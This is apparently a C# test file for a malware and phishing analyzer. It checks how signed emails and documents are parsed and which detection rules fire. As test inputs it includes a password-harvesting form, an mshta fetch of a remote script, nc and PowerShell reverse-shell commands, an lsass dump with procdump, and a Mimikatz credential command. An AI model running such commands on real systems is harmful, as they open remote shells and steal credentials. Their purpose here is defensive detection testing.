using System.Formats.Asn1;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Signed emails and documents, and rules that ordinary programs and texts must not match.</summary>
public sealed class SignedFileTests
{
    private const string DataType = "1.2.840.113549.1.7.1";
    private const string Page = "Content-Type: text/html\r\n\r\n<html><form action='https://collect.sign-in.cfd/p'><input type=password></form></html>";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    /// <param name="pieces">The length of the parts in which some programs write the content.</param>
    private static byte[] Signed(string? content, string type = DataType, int? pieces = null)
    {
        // The rest consists of certificates, which look like random bytes and name the sites of those who issued them
        var certificates = new byte[3000];
        new Random(7).NextBytes(certificates);
        "http://crl.authority.example/root.crl"u8.CopyTo(certificates.AsSpan(1000));

        var tag = new Asn1Tag(TagClass.ContextSpecific, 0);
        var writer = new AsnWriter(AsnEncodingRules.BER);
        using (writer.PushSequence())
        {
            writer.WriteObjectIdentifier("1.2.840.113549.1.7.2");
            using (writer.PushSequence(tag))
            using (writer.PushSequence())
            {
                writer.WriteInteger(1);
                using (writer.PushSetOf())
                {
                }

                using (writer.PushSequence())
                {
                    writer.WriteObjectIdentifier(type);
                    if (content is not null)
                    {
                        using (writer.PushSequence(tag))
                        {
                            var bytes = Encoding.ASCII.GetBytes(content);
                            if (pieces is null)
                            {
                                writer.WriteOctetString(bytes);
                            }
                            else
                            {
                                writer.WriteEncodedValue([0x24, 0x80, .. bytes.Chunk(pieces.Value).SelectMany(piece => (byte[])[4, (byte)piece.Length, .. piece]), 0, 0]);
                            }
                        }
                    }
                }

                writer.WriteOctetString(certificates);
            }
        }

        return writer.Encode();
    }

    private static string Email(byte[] signature, string type, string name) =>
        $"From: ana@contoso.example\r\nTo: bo@contoso.example\r\nSubject: Minutes\r\nMIME-Version: 1.0\r\nContent-Type: {type}\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nHello Bo, here are the minutes.\r\n" +
        $"--b\r\nContent-Type: application/pkcs7-mime; name={name}\r\nContent-Transfer-Encoding: base64\r\n\r\n{Convert.ToBase64String(signature)}\r\n--b--\r\n";

    [Fact]
    public void SignedEmail_IsNotSuspicious()
    {
        var result = Analyzer.Analyze("a.eml", Encoding.ASCII.GetBytes(Email(Signed(null), "multipart/signed; boundary=b", "smime.p7s")));

        Assert.Equal((ThreatVerdict.Benign, 0), (result.Verdict, result.RiskScore));
        Assert.Equal("Digital Signature (PKCS #7)", Assert.Single(result.Attachments!).DetectedFileType);
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("authority", StringComparison.Ordinal));
    }

    /// <summary>Outlook shows a message inside a signature, whoever signed it.</summary>
    [Theory]
    [InlineData(null)]
    [InlineData(100)]
    public void MessageInASignature_IsRead(int? pieces)
    {
        var result = Analyzer.Analyze("a.eml", Encoding.ASCII.GetBytes(Email(Signed(Page, pieces: pieces), "multipart/mixed; boundary=b", "smime.p7m")));

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.sign-in.cfd/p");
        Assert.Contains(result.WithAttachments(), a => a.FileName == "signed-message.eml" && a.MatchedRules.Any(r => r.RuleId == "NL-MAIL-010"));
    }

    /// <summary>Contracts are often signed like this, and keep their name.</summary>
    [Fact]
    public void DocumentInASignature_IsReadAsWhatItIs()
    {
        var result = Analyzer.Analyze("garden.bat.p7m", Signed("@echo off\r\nmshta https://files.sign-in.cfd/a\r\n"));

        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        Assert.Equal(("garden.bat", "Windows Batch Script"), (Assert.Single(result.Attachments!).FileName, result.Attachments![0].DetectedFileType));
    }

    [Fact]
    public void SignatureThatIsNotUnderstood_IsUnknown()
    {
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.p7s", Signed("hash", "1.3.6.1.4.1.311.2.1.4")).Verdict);
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.p7m", Signed("x", "1.2.3.4")).Verdict);

        // Something behind it, or cut off
        Assert.Equal("Unknown Binary", Analyzer.Analyze("a.p7m", [.. Signed(null), .. new byte[100]]).DetectedFileType);
        Assert.Equal("Unknown Binary", Analyzer.Analyze("a.p7m", Signed(null)[..^100]).DetectedFileType);
        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.p7m", [0x30, 0x80, 0x06, 0x09, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x07, 0x02, 0xA0, 0x80, .. new byte[40]]).Verdict);
    }

    /// <summary>Words that attackers use are also in manuals, licences and options of other programs.</summary>
    [Theory]
    [InlineData("openssl-enc -e -aes-256-cbc", false)]
    [InlineData("nc -e /bin/sh 203.0.113.9 4444", true)]
    [InlineData("nc 203.0.113.9 4444 -e cmd", true)]
    [InlineData("ncat -nv 203.0.113.9 4444 -e /bin/bash", true)]
    [InlineData("hdiutil attach -nobrowse -noautoopen garden.dmg", false)]
    [InlineData("Sub AutoOpen()\r\nEnd Sub", true)]
    [InlineData("ProcDump is a tool that writes the memory of a program to a file.", false)]
    [InlineData("procdump64.exe -accepteula -ma lsass.exe a.dmp", true)]
    [InlineData("procdump -ma 624 a.dmp", true)]
    [InlineData("Uses MiniDumpWriteDump for its crash reports.", false)]
    [InlineData("$c = New-Object System.Net.Sockets.TCPClient('garden.example', 80); $c.Connected", false)]
    [InlineData("$c = New-Object System.Net.Sockets.TCPClient('203.0.113.9', 4444); $s = $c.GetStream(); iex $d", true)]
    [InlineData("Get-Content a.txt -Encoding UTF8", false)]
    [InlineData("run -enc ZgBpAGwAZQBzAA==", true)]
    public void Rules_TellAToolFromAnAttack(string text, bool isAttack) =>
        Assert.Equal(isAttack, Analyzer.Analyze("a.txt", Encoding.ASCII.GetBytes($"Notes about our tools.\r\n{text}\r\n")).MatchedRules.Count > 0);

    /// <summary>Many ordinary programs contain the names of these functions.</summary>
    [Theory]
    [InlineData("System.Convert FromBase64String Net.WebClient DownloadFile DownloadString", false)]
    [InlineData("AutoOpen QueueUserAPC SetThreadContext VirtualAllocEx", false)]
    [InlineData("VirtualAllocEx WriteProcessMemory CreateRemoteThread", true)]
    [InlineData("powershell -EncodedCommand", true)]
    [InlineData("sekurlsa::logonpasswords", true)]
    public void Programs_AreJudgedByMoreThanOneFunction(string names, bool isSuspicious)
    {
        byte[] program = [.. "MZ"u8, .. new byte[58], 64, 0, 0, 0, .. "PE\0\0"u8, .. new byte[200], .. Encoding.ASCII.GetBytes(names.Replace(' ', '\0')), 0, .. Encoding.ASCII.GetBytes(names), 0];
        var result = Analyzer.Analyze("a.exe", program);

        Assert.Equal("Windows PE Executable (MZ/PE)", result.DetectedFileType);
        Assert.Equal(isSuspicious ? ThreatVerdict.Suspicious : ThreatVerdict.Unknown, result.Verdict);
    }
}
